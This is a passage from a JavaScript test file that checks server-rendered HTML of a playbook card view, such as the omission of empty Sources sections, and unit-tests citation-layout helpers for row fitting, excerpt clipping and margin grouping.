  assert.equal(edgeHtml.includes("Show [Inference] markers in text"), false);
  assert.equal(edgeHtml.includes("[Inference]"), false);

  const draftNoSourcesHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        onOpenRevisions: () => {},
        playbook: {
          id: "pb_draft_empty_src",
          slug: "pb-draft-empty-src",
          title: "Quick Inbox Draft",
          summary: "Draft note without sources.",
          source: "local",
        },
        detail: {
          content: {
            entry_kind: "tactic",
            knowledge_status: "draft",
            evidence_level: "L5",
            tags: [],
            thesis: "Quick capture note.",
            why_it_works: ["Quick capture note."],
            watch_outs: [],
            first_test: { experiment: "", pass_signal: "", kill_criteria: "" },
            how_to: { steps: [] },
            sources: [],
            conflicts: [],
            related: [],
            history: [{ at: "2026-12-10", action: "NEW", summary: "Quick capture." }],
          },
        },
      }),
    ),
  );
  assert.equal(
    draftNoSourcesHtml.includes('data-section-kind="sources"'),
    false,
    "omit empty Sources section when onOpenRevisions handles history",
  );
  assert.equal(draftNoSourcesHtml.includes('href="#pb-sec-sources"'), false);
  assert.equal(draftNoSourcesHtml.includes('class="qw-margin"'), false);
  assert.equal(draftNoSourcesHtml.includes('class="qw-pb-rail"'), false);
});

test("shared citationLayout pure helpers compute phrase lead trim, row fit, excerpt clipping, and margin piles", () => {
  // Phrase lead trimming skips trailing punctuation & spaces from a preceding citation
  assert.equal(citeLeadLength(". Next sentence"), 2);
  assert.equal(citeLeadLength("  Alpha"), 2);
  assert.equal(citeLeadLength("Already clean"), 0);

  // coverRestArea accounts for brief height, expanded reserve, and overflow tolerance
  assert.deepEqual(coverRestArea({ brief: 200, reserve: 282, row: 35, gap: 6 }), {
    area: 282,
    tolerance: 0,
  });
  assert.deepEqual(coverRestArea({ brief: 300, reserve: 282, row: 35, gap: 6 }), {
    area: 300,
    tolerance: 41,
  });

  // fitRows keeps all rows when they fit inside the measured budget
  const allFit = fitRows({
    heights: [35, 35, 35],
    gap: 6,
    fold: 34,
    area: 140,
    current: null,
  });
  assert.deepEqual(allFit.visible, [0, 1, 2]);
  assert.equal(allFit.hidden, 0);
  assert.equal(allFit.budget, null);

  // fitRows keeps the active expanded row visible and folds overflow rows into the fold button
  const folded = fitRows({
    heights: [35, 35, 35, 35],
    gap: 6,
    fold: 34,
    area: 170,
    current: { index: 2, height: 120 },
  });
  assert.ok(folded.visible.includes(2), "active expanded row must remain visible");
  assert.ok(folded.hidden > 0, "overflow rows should fold cleanly");

  // excerptClip stops at the last full line fitting within the remaining card budget
  assert.equal(excerptClip([20, 40, 60, 80], 100, 150), 40);
  assert.equal(excerptClip([20, 40], 100, 110), 0);

  // marginPiles joins adjacent groups when the next block's anchor lands inside the previous group's reserve
  const piles = marginPiles({
    anchors: [0, 60, 320],
    contents: [35, 35, 35],
    reserves: [116, 116, 116],
    gaps: [0, 12, 12],
  });
  assert.deepEqual(piles.joined, [true, false, false]);
});
